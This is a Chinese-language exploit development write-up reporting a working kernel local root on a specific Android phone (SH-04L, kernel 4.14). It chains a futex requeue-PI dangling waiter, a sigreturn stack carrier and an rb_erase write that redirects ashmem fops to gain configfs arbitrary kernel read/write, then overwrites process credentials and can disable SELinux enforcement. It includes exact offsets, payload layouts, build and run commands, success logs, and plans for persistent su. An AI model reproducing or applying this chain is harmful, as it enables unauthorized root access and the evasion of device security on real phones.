# 11 · 新链：sigreturn 载体 + `rt_mutex_dequeue/rb_erase` 写 + ashmem fops 重定向

> **状态：✅ 真机打通，拿到 root（2026-12-29）**
> 设备：AQUOS R3 SH-04L / SM8150 / `4.14.190-perf #5` / Android 11 / SELinux Enforcing
> 代码：`exploit/src/core/lsp.c`（入口 `./lsp_gl --lsp`）
> 二进制：`bin/lsp_gl_arm64`

---

## 0. 一句话看懂

```
FUTEX_CMP_REQUEUE_PI 制造 pi_blocked_on 悬空 UAF
  → B 线程 sys_rt_sigreturn 把 0x200 字节 vregs 拷到内核栈（覆盖 do_futex 的 rt_waiter）
  → sched_setattr(B) 触发 rt_mutex_adjust_prio_chain
  → [7] rt_mutex_dequeue → rb_erase 做一次受控写：*(ashmem_misc.fops) = holder 栈表地址
  → 用 ashmem fd 走 configfs 的函数指针 → 任意内核读/写
  → 遍历 init_task.tasks 找到自己 cred，uid..fsgid 清零 + cap 填满
  → uid=0
```

一次成功运行的关键日志（完整见 §7）：

```
[*] lsp: gate owner(tid=3637)=1 waiter(tid=3636)=1
[*] lsp: CMP_REQUEUE_PI ret=-1 errno=35
[*] lsp[B]: WAIT_REQUEUE_PI ret=-1 errno=110
[*] lsp: sched_setattr(B,tid=3636,nice=19) ret=0 errno=0
[*] lsp: probe ashmem_misc.fops=0xffffff801d5fbcb0 (holder=0xffffff801d5fbcb0)
[+] lsp: ashmem_misc.fops restored to 0xffffff941f416308 (window closed)
[*] lsp: cred uid=0 euid=0 (readback)
[+] lsp: ROOT reached (uid=0 euid=0)
# uid=0(root) gid=0(root) ... context=u:r:shell:s0
```

---

## 1. 为什么换掉旧链

旧链（`main.c` 的 `--shell`）最后卡在「写原语落地」：需要 KernelSnitch 拿到
`mm_struct` → 推算 slab 页 → 在该页里造 `fake_lock` / `fake_top_waiter` / `fake_task`，
才能满足 `rtmutex.c:550` 的 `task_top_pi_waiter(task)` 检查；同时 `pselect` 载体
的 120 B 可控区与 `rt_waiter`（`T-0x190`）**零重叠**（见 `old` 分支 `docs/03-pselect-cannot-reach-waiter.md`）。

新链对这两点都不再依赖：

| 旧链的墙 | 新链怎么绕过 |
|---|---|
| 页只能靠 KernelSnitch 泄漏，稳定性看运气 | **不需要页**。三个 fake 对象全放在 B 线程自己的内核栈里（`sys_rt_sigreturn` 的 0x200 字节拷贝） |
| `rtmutex.c:550` 要 `task_top_pi_waiter(task)`，需要页内 `fake_task` | `sched_setattr` 走的 `rt_mutex_adjust_pi()` 里 `orig_waiter = NULL`，`[550]` 分支**整体跳过**（`cbz x27`） |
| `pselect` 载体够不到 waiter | sigreturn 载体 0x200 字节落在 `T-0x280`，waiter 在 `T-0x190`（缓冲区 **+0xF0**），完全覆盖 |
| 需要 `rb_erase` 的 [11]（`rt_mutex_adjust_prio_chain` 尾部） | 改走 **[7] `rt_mutex_dequeue(lock, waiter)` → `rb_erase(waiter->tree_entry)`**，在 `[7]` 就完成写，后面 `[9] owner==NULL` 直接 return |

---

## 2. 整链总览

```mermaid
flowchart TD
    S0["fit_slide_self()<br/>slide → kaslr_base"] --> S1["perf 采样 el0_svc<br/>leak_current_x22 → self_task"]
    S1 --> S2["fork holder 子进程<br/>pselect(320) 栈上铺 fake fops 表<br/>perf 采 do_select sp+0x3b0 → H"]
    S2 --> S3["B: FUTEX_LOCK_PI(chain) 持锁<br/>A: LOCK_PI(target) 持锁后阻塞到 chain"]
    S3 --> S4["FUTEX_CMP_REQUEUE_PI<br/>→ -EDEADLK (errno 35)<br/>B->pi_blocked_on 悬空 = B栈 T-0x190"]
    S4 --> S5["B: WAIT_REQUEUE_PI 超时返回<br/>raise(SIGUSR1) → handler 改 vregs<br/>sigreturn 把 0x200B 拷到 T-0x280"]
    S5 --> S6["主线程忙等 phase=2<br/>立刻 sched_setattr(B, nice=19)"]
    S6 --> S7["[7] rt_mutex_dequeue → rb_erase<br/>*(ashmem_misc.fops) = H"]
    S7 --> S8["open ashmem → misc_open 调 fake open<br/>ashmem_ioctl/configfs 混淆<br/>configfs 任意读写 → 改 cred"]
    S8 --> S9["uid=0 (fork+exec sh 可选)"]
```

栈几何（相对 B 线程进入 `sys_futex` 时的 `T`）：

| 对象 | 位置 | 在 vregs 缓冲区内 |
|---|---|---:|
| `sys_rt_sigreturn` 帧 | `T-0x50`（stp）后 `sub sp,#0x240` → 拷贝目标 `sp+0x10` | — |
| vregs 缓冲区（0x200 字节） | `T-0x280 .. T-0x080` | `+0x000` |
| **P** = fake `rt_mutex`（0x20 B） | `T-0x280` | `+0x000` |
| **L** = fake top waiter（0x50 B，实际用 0x48） | `T-0x260` | `+0x020` |
| **W** = do_futex 的真实 `rt_waiter`（0x50 B） | `T-0x190` | **`+0x0F0`** |
| 余下 0xB0 字节 | `T-0x140 .. T-0x080` | `+0x140` |

> 所有数值都来自 `~/sym/kernel.elf` 对 `sys_rt_sigreturn` / `sys_futex` / `do_futex`
> 的反汇编，并在真机上用 watchdog 采样到的实际 `waiter` 指针交叉验证过。

---

## 3. 各环节细节

### 3.1 触发：三方 futex + `-EDEADLK`

三个 futex word：`f_pi_chain`（B 持有）、`f_pi_target`（A 持有）、`f_wait`（B 等待）。

- B：`FUTEX_LOCK_PI(f_pi_chain)` → 持有；随后 `FUTEX_WAIT_REQUEUE_PI(f_wait, expect=0, &f_pi_target)`。
- A：`FUTEX_LOCK_PI(f_pi_target)` → 持有；再 `FUTEX_LOCK_PI(f_pi_chain)` → 阻塞在 B 上
  （A 的 `pi_blocked_on` 指向 B）。
- 主线程轮询 `/proc/self/task/<tid>/stat` 等 A、B 都到 `S`（`gate owner=1 waiter=1`），
  再 `FUTEX_CMP_REQUEUE_PI(f_wait, 1, 1, &f_pi_target)`。

结果就是 `ret=-1 errno=35 (EDEADLK)`：requeue 的 rollback 把 **B 的 `pi_blocked_on` 留成了
悬空指针**（指向 B 自己内核栈上的 `rt_waiter` = `T-0x190`），但 B 的线程从
`FUTEX_WAIT_REQUEUE_PI` 返回时这个 waiter 已经不再属于任何锁。

> **注意（SH-04L 特有）**：4.14 的 `FUTEX_WAIT_REQUEUE_PI` timeout 按**绝对 ktime** 解释
> （只有 `FUTEX_WAIT` 才会 `ktime_add(now, rel)`），所以必须传 `CLOCK_MONOTONIC` 的
> `now + 1.5s`，传相对 500ms 会在 1ms 内就 `ETIMEDOUT`（`errno=110`）。

### 3.2 载体：`sys_rt_sigreturn` 的 0x200 字节 vregs 拷贝

反汇编确认（偏移相对 `_text`）：

- `sys_rt_sigreturn`（`0x89fa8`）：`stp x29,x30,[sp,#-80]!` → `sub sp,sp,#0x240`，
  校验 `fpsimd_context.magic == 0x46508001`、`size == 0x210`，然后
  `__arch_copy_from_user(sp+0x10, user_fpsimd+0x10, 0x200)`，再 `fpsimd_update_current_state()`。
- 拷贝源是用户态 `ucontext_t` 里的 `vregs[32]`（`fpsimd_context` 起始 +0x10），
  **用户态可以任意改**：handler 里 `memcpy(res+0x10, g_vregs, 0x200)` 即可。
- 拷贝目标 `T-0x280`，正好盖住 `T-0x190` 起的 `rt_waiter`。

B 线程流程（`lsp_waiter_thread`）：

1. 先用 `sample_kstack_T()` 拿到自己的 `T`，按 `T-0x280` 布好 `g_vregs`；
2. `FUTEX_LOCK_PI(chain)`，等 A 准备好；
3. `FUTEX_WAIT_REQUEUE_PI` 阻塞 → 被 requeue 死锁唤醒/超时返回（`errno=110`）；
4. `raise(SIGUSR1)` → handler 写 `ucontext.vregs` → 返回用户态时内核走
   `sys_rt_sigreturn` 把 0x200 字节拷到内核栈；
5. **之后绝不能有任何 syscall**（见 §4.3），只在用户态置 `phase=2` 并自旋，
   等主线程来触发。

### 3.3 payload 布局

`g_vregs[0x200]`（即 `T-0x280` 起）：

| vregs 偏移 | 内核地址 | 内容 | 作用 |
|---|---|---|---|
| `+0x000` | `T-0x280` | P：`wait_lock=0` | fake `rt_mutex`，`[5] raw_spin_trylock` 一次成功 |
| `+0x008` | `T-0x278` | P：`waiters.rb_root.rb_node = L` | `rb_erase` 的 root |
| `+0x010` | `T-0x270` | P：`waiters.rb_leftmost = L` | `rb_erase_cached` 的 leftmost（`!= W`，走 case1/2） |
| `+0x018` | `T-0x268` | P：`owner = 0` | `[6] owner != top_task` 通过；`[9]` 因 owner==NULL 直接 return |
| `+0x020` | `T-0x260` | L：`__rb_parent_color = 1` | 黑根，`rb_insert_color` 立即停 |
| `+0x028` | `T-0x258` | L：`rb_right = 0` | 插入 W 时被写 |
| `+0x030` | `T-0x250` | L：`rb_left = 0` | |
| `+0x058` | `T-0x228` | L：`lock = P`（`+0x38`） | `rt_mutex_top_waiter` 的 `BUG_ON(w->lock != lock)` |
| `+0x060` | `T-0x220` | L：`prio = 120`（`+0x40`） | 比 W 的 prio 小 → W 插入后走右子树，leftmost 仍是 L |
| `+0x068` | `T-0x218` | L：`deadline = 0` | |
| `+0x0F0` | `T-0x190` | W：`__rb_parent_color = H` | **写出的 value**；也是 `rb_erase` 的 parent |
| `+0x0F8` | `T-0x188` | W：`rb_right = target` | **写出的指针**（child） |
| `+0x100` | `T-0x180` | W：`rb_left = 0` | |
| `+0x120` | `T-0x160` | W：`task = self_task`（`+0x30`） | |
| `+0x128` | `T-0x158` | W：`lock = P`（`+0x38`） | `[4] lock = waiter->lock` |
| `+0x130` | `T-0x150` | W：`prio = 110`（`+0x40`） | 既不等于 120 也不等于 139（`task->prio`） |
| `+0x138` | `T-0x148` | W：`deadline = 0` | |

关键点：W 是 `do_futex` 栈帧里那个**真实**的 `rt_waiter`，它的偏移 `0xF0` 是通过
watchdog 采样到的实际指针反推出来的（`waiter == V+0xF0`），不是照抄其它设备的 `+0x100`。

### 3.4 写原语：`[7] rt_mutex_dequeue` → `rb_erase`

`rt_mutex_adjust_prio_chain(task=B, chwalk, orig_waiter=NULL, orig_lock=NULL, ...)`：

1. `p->pi_blocked_on`（悬空 = W）非空 → `waiter = W`；
2. `orig_waiter == NULL` ⇒ `top_waiter = NULL` ⇒ **`[550]` 的 `task_top_pi_waiter` 分支跳过**；
3. `[4] lock = waiter->lock = P`；`[5] raw_spin_trylock(&P->wait_lock)` 成功；
4. `[6] rt_mutex_owner(P) == 0 != top_task(B)`；
5. `[7] rt_mutex_dequeue(P, W)`：`RB_EMPTY_NODE(&W->tree_entry)` 为假（pc=H 非 0）
   → `rb_erase_cached(&W->tree_entry, &P->waiters, &P->waiters.leftmost)`。

`rb_erase_cached` case1（`node->rb_right == target`、`rb_left == NULL`）：
`__rb_change_child(node, child=target, parent=H&~3, root)`：

- 因为 `parent(H)->rb_left` 读的是 `H+0x10`（= holder 表里 read 槽 = `configfs_read_file`，
  `!= W`）→ 走 `parent->rb_right = child`，即 `*(H+0x08) = target`（**副作用**：把 holder 表
  的 `llseek` 槽写成 target，该槽后续不使用，无害）；
- 接着 `child->__rb_parent_color = pc` → **`*(target) = H`，即 `*(ashmem_misc.fops) = holder 栈表`**；
- `rb_erase` 之后走 `[9] owner == NULL` → `return 0`，链在这里结束，不会再碰 fake 结构。

所以一次触发只改两处：`ashmem_misc.fops`（目标）和 `H+0x08`（副作用，可忽略）。

### 3.5 holder：`pselect(320)` 栈上的 fake fops 表

- holder 是 `fork()` 出来的子进程，`dup2` 把 fd 3..319 全指向同一个不可读 pipe 读端
  → 位图里任何置位都对应一个有效 fd 且不会 ready。
- `pselect6(320, in, out, ex, NULL)`：`nfds=320 ≤ 320` 走 `core_sys_select` 的
  `stack_fds` 栈缓冲（`6 * FDS_BYTES(320) = 6*40 = 240 ≤ 256`）。
- 三个 fd_set 各 5 个 64-bit word，共 15 words = **120 字节**，正好是一张
  `file_operations` 表的有效范围（0x00..0x78）：

| word | 偏移 | 值 | 表项 |
|---:|---|---|---|
| 0 | 0x00 | 0 | `owner`（`[7]` 写副作用 `H+0x08` 落在 word1） |
| 1 | 0x08 | `noop_llseek` | `llseek`（会被写成 target，不用） |
| 2 | 0x10 | `configfs_read_file` | `read` |
| 3 | 0x18 | `configfs_write_bin_file` | `write` |
| 9 | 0x48 | `ashmem_ioctl` | `unlocked_ioctl` |
| 10 | 0x50 | `ashmem_compat_ioctl` | `compat_ioctl` |
| 11 | 0x58 | `ashmem_mmap` | `mmap` |
| 12 | 0x60 | `ashmem_open` | `open` |
| 14 | 0x70 | `ashmem_release` | `release` |

- 表地址 `H`（= `stack_fds` 的地址）用 perf 采样得到：`PERF_COUNT_SW_CPU_CLOCK` +
  `PERF_SAMPLE_REGS_INTR` 采样 holder 自己，过滤 IP 落在 `do_select` **函数体内**
  `[0x218308, 0x2188d4)`，取 `sp + 0x3b0` 作为候选，按票数取众数（≥2 票）。
- 采样完 `pselect6(..., NULL)` 永久阻塞，把整块栈帧连同 fake 表冻住。
- 因为表里补齐了 `ashmem_open/mmap/release/compat_ioctl`，窗口期内系统里其它进程
  open/mmap ashmem 也不会踩坏。

### 3.6 换 `ashmem_misc.fops` 与毫秒级窗口

`ashmem_misc` 是 `miscdevice`，`misc_open()` 的流程是：

1. 取 `misc->fops`，把 `file->private_data = miscdevice`（`ashmem_misc`）；
2. 调 `fops->open()`（0x60）→ 我们换成 `ashmem_open`，它把 `private_data` 换成 `ashmem_area`。

窗口内用已打开的 ashmem fd（`open` 已经走过 fake `open`）：

- 先用 `configfs_read_file` 读 `ashmem_misc.fops` 应等于 `H` —— 这是**无副作用的写原语探针**；
- 校验通过后立刻用 `configfs_write_bin_file` 写回**真实** `ashmem_fops` 地址并读回校验，
  `fops` 重定向窗口只有这两次 syscall 的时间（毫秒级）。

真实 `ashmem_fops` 的地址用**字段指纹扫描**得到：在候选地址 ±0x40000 范围内按 4 KiB 页读
`configfs` 任意读，找 `+0x60 == ashmem_open && +0x48 == ashmem_ioctl` 的位置。实测偏差是
`-0x800`（链接期 `0x1796b08` → 运行时 `kbase+0x1796308`），扫描比硬编码稳。

### 3.7 configfs 任意读 / 写

`ashmem_area->file`（`private_data`）被当 `struct configfs_buffer *` 用（函数指针混淆）。
SH-04L 实测布局（反汇编 `configfs_read_file@0x2a5888` / `configfs_write_bin_file@0x2a5d78`）：

| 字段 | 偏移 |
|---|---|
| `page` | `0x10` |
| `mutex` | `0x20`（0x20 字节；`DEBUG_MUTEXES/LOCKDEP` 全关） |
| `needs_read_fill` | `0x40` |
| `read_in_progress` / `write_in_progress` | `0x44` / `0x45` |
| `bin_buffer` | `0x48` |
| `bin_buffer_size` | `0x50` |
| `cb_max_size` | `0x54` |

> ⚠️ 仓库里 `devices/sh04l/target.h` 原先写的是 `0x50/0x58/0x60/0x64`（整体偏 0x10，是
> 带 lockdep 配置的值）。已按 SH-04L 的 kernel.elf 修正为 `64/72/80/84`。

写（`configfs_write_bin_file`）：`name` blob 里填 `mutex=0`、`bin_buffer=目标`、
`bin_buffer_size=len`、`cb_max_size=0`，`write()` → 直接写内核地址。
**注意 bin 变体在 misc 文件上会先解引用 `dentry->d_fsdata`（`+0x58`）**，所以它只能在
`ashmem_area` 已被 `ashmem_open` 换成合法 `ashmem_area` 之后、用当前 fd 触发；
`name` blob 通过 `ASHMEM_SET_NAME` 写入 `asma->name`（`blob` 起始即 `name` 起始，
`name` 前 11 字节是 `"dev/ashm"` 前缀，所以字段偏移要减 `LSP_NAME_PREFIX_LEN`）。

读（`configfs_read_file`，非 bin）：把 `needs_read_fill` 置 0、`page = target - pos`，
`pos = ASHMEM_PREFIX_COUNT - len`（`count` 字段实为固定前缀 `"dev/ashm"` 的 8 字节值，
天然很大，所以 `simple_read_from_buffer(buf, count, ppos, page, count)` 里
`ppos` 比 `count` 小 `len` → 从 `page + pos = target` 开始读）。

### 3.8 root 阶段

1. `init_task.tasks`（`init_task@0x259cb80`，`tasks@+0x550`）遍历链表，按 `pid` 找目标
   （默认自身；`LSPRIV_TARGET_PID` 可指定别的进程），找不到 pid 就退回 tgid 匹配；
2. 读 `task->cred@0x800` / `real_cred@0x7f8`；
3. 写 0 到 `cred+0x04` 起 32 字节（`uid..fsgid` 8 个 u32），`+0x30/+0x38/+0x40`
   （permitted / effective / bounding）填 `CAP_FULL`；
4. 读回 `uid/euid` 校验，`getuid()/geteuid()==0`；
5. `LSPRIV_PERMISSIVE=1` 时向 `selinux_state+1`（`enforcing`）写 0。

root 之后若带 `LSP_EXEC_SHELL=1`：**不能直接 `execl()`**（见 §4.3 最后一条），
改为 `fork()` 出单线程子进程再 `exec /system/bin/sh`，父进程 `_exit(0)`。

---

## 4. 思考方法与调试逻辑

这一节记录「怎么把一串未知压成可判定的实验」，比结论本身更可复用。

### 4.1 总原则

1. **能在离线反汇编里定的，绝不上机猜。**
   栈几何（`T-0x280` / `T-0x190`）、`configfs_buffer` 字段偏移、`file_operations` 槽位、
   `do_select` 帧大小、`rt_mutex_adjust_prio_chain` 的每个分支，全部先在
   `kernel.elf` + 内核源码里读清楚，真机只用来验证。
2. **每个未知都配一个最小的、可判定的探针开关。**
   不靠「看起来对了」，而是让一个开关把「是/否」变成现象：

| 问题 | 开关 | 判定 |
|---|---|---|
| holder 的 `stack_fds` 到底在哪 | `LSP_HOLDER_ONLY=1` | 只起 holder、不触发，看 `holder table` 与 perf 候选票数 |
| payload 到底有没有落到 B 的内核栈 | `LSP_SPIN_TEST=1`（把 fake `wait_lock` 置 1） | 触发后主线程应卡在 `[5] retry`，watchdog 打出 `lock == P` |
| 链读到的 `waiter/lock` 是否是我们布的 | `LSP_CRASH_TEST=1`（把 `W->lock` 改成 `0xdead0000`） | 触发即 panic，否则说明根本没读到 payload |
| 主线程卡在链的哪一行 | watchdog（绑另一核）+ perf 采样 + logcat | `chain ip=... sp=... task=... waiter=... lock=...` |

3. **先否定，再肯定。** 每次「没成功」都先检查是不是**我们的观测被覆盖/错位**，
   而不是直接怀疑内核机制（见下面几个真实案例）。

### 4.2 关键事件时间线（症状 → 假设 → 实验 → 结论）

| # | 症状 | 假设 | 实验 | 结论 |
|---|---|---|---|---|
| 1 | 触发 `sched_setattr` 后主线程 `R` 态不返回 | 卡在 `rt_mutex_adjust_prio_chain` 的 retry 循环 | watchdog perf 采样 → 采样 IP 全落在 `raw_spin_trylock(&lock->wait_lock)` retry 循环 | **payload 确实被链读到了**，只是 `lock` 值不合法（首字非 0） |
| 2 | 同一份 payload 一次卡死、一次 panic | 取决于 `waiter->lock` 指向内存的首字 | 加寄存器转储（watchdog 采 `x24/x25/...`） | 链读到的 `lock = 0xffffff90dc07af24`，落在内核 `.data` 的某处（`__vfs_write+0x104` 的残留），**不是 P** |
| 3 | 为什么 `lock` 不是我们写的 `W->lock` | B 在 `sigreturn` 之后还调了 `pr_info()`（`write()`） | 把 B 的 `sigreturn` 后日志全删、只用用户态原子写；实测 `lock == P` | **`write()` 用同一内核栈把 `T-0x280` 起的 payload 覆盖了** |
| 4 | 删掉日志后仍偶发 `lock` 不对 | B 置 `phase=2` 后主线程还在 `usleep` 轮询（每次 `usleep` 是 syscall / 让出 CPU） | 改为：先备好 perf+watchdog，主线程纯用户态忙等 `phase==2`，紧接着 `sched_setattr` | 窗口从「几毫秒」压到「同一时间片内」，稳定命中 |
| 5 | 之前设 `W` 偏移 `0xE8` 时卡死/panic 不稳定 | waiter 实际偏移是 `0xF0` | watchdog 采到 `waiter = V+0xF0`（`0xffffff801799bd30`，`V=...bc40`） | 回到 `0xF0`；`0xE8` 那次是两条错误恰好抵消 |
| 6 | holder 采样的候选算出来落到栈外未映射地址 | `do_select` 序言/尾声里 `sp` 还在调整 | 把过滤范围收窄到 `do_select` **函数体内**（`0x218308..0x2188d4`，即 `sub sp,#0x300` 之后到 `add sp,#0x300` 之前） | 直接用 `SP` 而不用 `x19`；`sp+0x3b0` 稳定命中 |
| 7 | 触发后 `ashmem_misc.fops` 读回正确，但恢复写失败 / panic 在 `report_usercopy` | 目标地址算错或写错位置 | 反汇编 `misc_open` 与 `configfs_read_file` 确认字段；看 panic 栈 | 用 `lsp_cfg_read64` 读到的不是 fops 而是别的字段 → 说明读通道本身不通（见 #8） |
| 8 | `configfs` 读 `/sys/...` 或写回时 `report_usercopy` panic | `configfs_read_file` 的 `count`（前缀）或 `page` 偏移算错 | 在设备上打 `set_name`/`GET_NAME` 回读、算 `pos` 与 `page`；核对 `simple_read_from_buffer` 反汇编 | `pos = ASHMEM_PREFIX_COUNT - len`、`page = target - pos`；`GET_NAME` 验证 blob 写入生效 |
| 9 | 校验写原语后恢复 `ashmem_fops` 时，直连地址不对 | `ashmem_fops` 在 rodata，链接期与运行时差 `-0x800` | 用字段指纹在 ±0x40000 范围扫描 | `delta=-2048`，扫描法稳定，不依赖硬编码 |
| 10 | `ROOT reached` 后进程 `R` 态自旋不退、随后 `/data` 卡死 | 多线程主进程 `execl()` 卡在 `de_thread()` 等兄弟线程退出 | 改 `fork()` + 子进程 `exec` + 父进程 `_exit` | root shell 正常（`uid=0`），父进程干净退出 |
| 11 | 不带 shell 直接运行时，`echo RC` 出来了但 adb 不返回 | holder 子进程继承了 adb 的 stdout，父进程退出后它仍持有管道 | holder 启动即把 0/1/2 重定向到 `/dev/null`，主循环每 100 ms 轮询共享 `stop` 标志自退 | adb 立即返回 |
| 12 | 让 holder 自退后再退出，设备直接 panic 重启 | `pc: init_task+0x0`，`lr: filp_close+0x38`，栈是 `exit_files → put_files_struct → filp_close` | 反汇编 `filp_close`：`f_op->flush` 在 `+0x68`；该 fd 的 `f_op` 指向**已退出 holder 的栈**，栈被回收后槽位是垃圾 | **必须在 holder 还活着时先 `close(g_ctl_fd)`**，再停 B / 停 holder |
| 11 | 早期 `--leak-only` 全 `none`、KernelSnitch 失败 | 与设备负载无关？ | 对照设备上旧的 `gl04h`/`ghostlock` 同样失败 | 与本次改动无关；新链根本不需要 KernelSnitch |

### 4.3 通用教训

1. **「写进内核栈」之后不能有任何 syscall。**
   任何系统调用（哪怕 `write(1, ...)`）都会复用同一个内核栈底，把 payload 冲掉。
   B 在 `sigreturn` 后只做用户态原子写 + 自旋。
2. **触发窗口要压到同一时间片。**
   主线程先完成所有准备（perf、watchdog 线程绑到别的核、`sched_setattr` 参数），
   再用纯用户态忙等 `phase==2`，发现后立即进内核，中间不打印、不 `usleep`。
3. **perf 采样过滤范围要精确到函数体。**
   序言/尾声的 `sp` 与函数体差一个 `sub sp,#0x300`，会把候选算到栈顶之外（未映射）。
4. **地址换算要对齐口径。**
   本内核 perf 采到的 `IP` 与符号 `off` 的关系是 `runtime = kaslr_base + off`
   （**不叠加** `g_image_delta=-0x800`；那是 kgsl 物理加载换算用的），
   `lsp_addr()` 因此写成 `g_kbase + off`；而 rodata 里的 `ashmem_fops` 与链接地址
   又有 `-0x800` 偏差，所以最后一步用指纹扫描而不是硬编码。
5. **多线程进程里不要直接 `exec`。**
   `exec` 会等所有兄弟线程退出（`de_thread`），而 B/watchdog 在用户态自旋不会响应，
   主线程卡在 `D` 态并连带把 `/data` 拖住。`fork()` 后由单线程子进程 `exec` 即可。
6. **别把「同一份 payload 一次崩一次不崩」当成随机失败。**
   它通常意味着 payload 的某个字段恰好落在一个「有时为 0」的内存上——
   用寄存器转储就能直接看到真实值（本案 `lock` 就是 `__vfs_write` 残留）。

---

## 5. 踩坑与修正清单

| 项 | 错误做法 | 正确做法 |
|---|---|---|
| `rt_waiter` 在 vregs 里的偏移 | 照抄其它设备 `+0x100`；或改为 `0xE8` | SH-04L 实测 **`0xF0`**（`T-0x190`，`vregs=T-0x280`） |
| fake lock 的 `waiters.leftmost` | 留 0 | 必须指向 L（`rb_erase_cached` 的 leftmost 参数） |
| fake top waiter L 的 `lock` 字段 | 0 | 必须等于 P（`rt_mutex_top_waiter` 的 `BUG_ON`） |
| W 的 `prio` | 120（等于 L，会乱序）或 139（等于 `task->prio`） | **110**，既不等于 120 也不等于 139 |
| `pselect6` 的 `nfds` | 640（走 `kvmalloc`，栈上没有表） | **320**（`6*40=240 ≤ 256` 走 `stack_fds`） |
| holder 采样 | 取 `get_fd_set` 里的 `x19` | 用 `do_select` 函数体内 `sp+0x3b0` |
| `sigreturn` 后日志 | `pr_info`（触发 `write()`） | 只留用户态原子写 |
| `FUTEX_WAIT_REQUEUE_PI` 超时 | 相对 500ms | 绝对 `CLOCK_MONOTONIC now+1.5s` |
| `configfs_buffer` 偏移 | `0x50/0x58/0x60/0x64`（带 lockdep 的值） | `0x40/0x48/0x50/0x54`（已修 `sh04l/target.h`） |
| `ashmem_fops` 还原地址 | 直接 `kbase + 0x1796b08` | 字段指纹扫描（实测 `-0x800`） |
| root 后起 shell | 多线程主进程直接 `execl` | `fork()` + 子进程 `exec` + 父进程 `_exit` |
| 收尾时关 fd 的顺序 | 先杀 holder 再退出（开着的 ashmem fd 的 `f_op` 指向已释放的 holder 栈） | **先 `close(g_ctl_fd)`**（holder 还活着、表仍有效、`flush` 槽=0），再停线程/停 holder |
| holder 的 stdio | 继承 adb 管道（adb 等不到 EOF 挂住） | holder 一开始就把 0/1/2 重定向到 `/dev/null` |
| 线程收尾 | B 在用户态死循环、A `pause()` 永不返回 | 全局 `g_stop` + 共享 `g_sh->stop`，B/A/holder 各自退出，主线程 `_exit` |
| 地址换算 | `kbase + off + g_image_delta` | `kbase + off`（`lsp_addr` 已改） |

---

## 6. 构建与运行

```bash
CC=~/android-ndk/android-ndk-r25c/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android30-clang

$CC -O2 -w -Isrc/core -Isrc/devices \
  -DTARGET_CONFIG_H=\"sh04l/target.h\" -DUSE_SENDMSG_CARRIER=1 \
  -fPIE -pie -pthread \
  src/core/main.c src/core/util.c src/core/slide.c src/core/slide_kgsl.c \
  src/core/fops.c src/core/pipe_physrw.c src/core/root.c src/core/miniadb.c \
  src/core/umh_root.c src/core/sendmsg_carrier.c src/core/kstack.c \
  src/core/ghostlock_uaf.c src/core/lsp.c \
  -llog -o lsp_gl
```

运行：

```bash
adb push lsp_gl /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/lsp_gl

# 完整链路（拿到 uid=0 后退出）
adb shell 'cd /data/local/tmp && ./lsp_gl --lsp'

# 拿到 root 后直接给 root shell
adb shell 'cd /data/local/tmp && printf "id\ngetenforce\nexit\n" | LSP_EXEC_SHELL=1 ./lsp_gl --lsp'
```

环境变量：

| 变量 | 说明 |
|---|---|
| `LSP_HOLDER_ONLY=1` | 只起 holder 并泄漏 `stack_fds` 地址，不触发、不写内核 |
| `LSP_SPIN_TEST=1` | 把 fake `wait_lock` 置 1，触发后链在 `[5]` 自旋，用来证明 payload 落栈 |
| `LSP_CRASH_TEST=1` | 把 `W->lock` 改成 `0xdead0000`，触发即 panic，用来证明链读到 payload |
| `LSP_EXEC_SHELL=1` | root 后 fork+exec `/system/bin/sh` |
| `LSPRIV_PERMISSIVE=1` | 同时把 `selinux_state.enforcing` 写 0（仅内存态，重启恢复） |
| `LSPRIV_TARGET_PID=<pid>` | 改别的进程的 cred（默认自身） |

---

## 7. 实测日志（2026-12-29，重启后干净环境）

```
[*] lsp: fops words llseek=0xffffff8deb67a6e0 read=0xffffff8deb725888 write=0xffffff8deb725d78 ioctl=0xffffff8dec166860
[*] kstack: base=0xffffff8023f18000 samples=116 T=0xffffff8023f1bec0
[*] lsp: vregs ready T_b=0xffffff8023f1bec0 V=0xffffff8023f1bc40 P=0xffffff8023f1bc40 L=0xffffff8023f1bc60 W=0xffffff8023f1bd30 target=0xffffff8dedb61108
[*] lsp: gate owner(tid=3593)=1 waiter(tid=3592)=1
[*] lsp: CMP_REQUEUE_PI ret=-1 errno=35
[*] lsp[B]: WAIT_REQUEUE_PI ret=-1 errno=110
[*] lsp: sched_setattr(B,tid=3592,nice=19) ret=0 errno=0
[*] lsp: carrier sigreturn rr=0 errno=0 handler=1 q0h=0xffffff8023f1bc60
[*] lsp: opened ashmem fd=5, probing ashmem_misc.fops @ 0xffffff8dedb61108
[*] lsp: probe ashmem_misc.fops=0xffffff8023f13cb0 (holder=0xffffff8023f13cb0)
[*] lsp[dbg]: cand A0=0xffffff8decc16b08 open_slot=0xb0000000a ioctl_slot=0x500000004 (want open=0xffffff8dec1672f0 ioctl=0xffffff8dec166860)
[*] lsp[dbg]: scan found ashmem_fops=0xffffff8decc16308 (delta=-2048)
[+] lsp: ashmem_misc.fops restored to 0xffffff8decc16308 (window closed)
[*] lsp: root stage target tgid/pid=3590
[*] lsp: task=0xfffffff3ca0c4b00 comm=lsp_gl pid=3590 tgid=3590 cred=0xfffffff3ca1840c0 real_cred=0xfffffff3ca1840c0
[*] lsp: cred uid=0 euid=0 (readback)
[*] lsp: getuid=0 geteuid=0
[+] lsp: ROOT reached (uid=0 euid=0)
```

带 `LSP_EXEC_SHELL=1` 时（另一次运行）：

```
[*] lsp: fork+exec /system/bin/sh ...
[*] lsp: child sh pid=3640 (parent exiting)
SH-04L:/data/local/tmp # uid=0(root) gid=0(root) groups=0(root),1004(input),... context=u:r:shell:s0
SH-04L:/data/local/tmp # Enforcing
```

不带 `LSP_EXEC_SHELL` 时：`RC=0`、adb 立即返回、设备侧 0 个 `lsp_gl` 残留（已实测）。

---

## 8. 局限与下一步

- **root 是单进程凭据级**：改的是目标进程的 `cred`，重启即恢复；不是持久化 root。
- **SELinux 域没变**：进程 domain 仍是 `u:r:shell:s0`，SELinux 仍 `enforcing=1`。
  对 `/system` 写、装 su 仍会被 SELinux 拦；需要 `LSPRIV_PERMISSIVE=1`（只写
  `selinux_state.enforcing=0`）或进一步改 cred 的 `security` 指针 / 切 domain。
- **收尾**：现版本会先 `close(g_ctl_fd)` → 置 `g_stop`/`g_sh->stop` → B/A 线程与 holder 子进程退出 → `_exit(r)`，
  自己跑完不留进程、不卡 adb（`./lsp_gl --lsp` 退出码 0）。
- 下一步可做：permissive 验证 → 用 root 写 `su`（或 `magisk` 风格）与持久化；
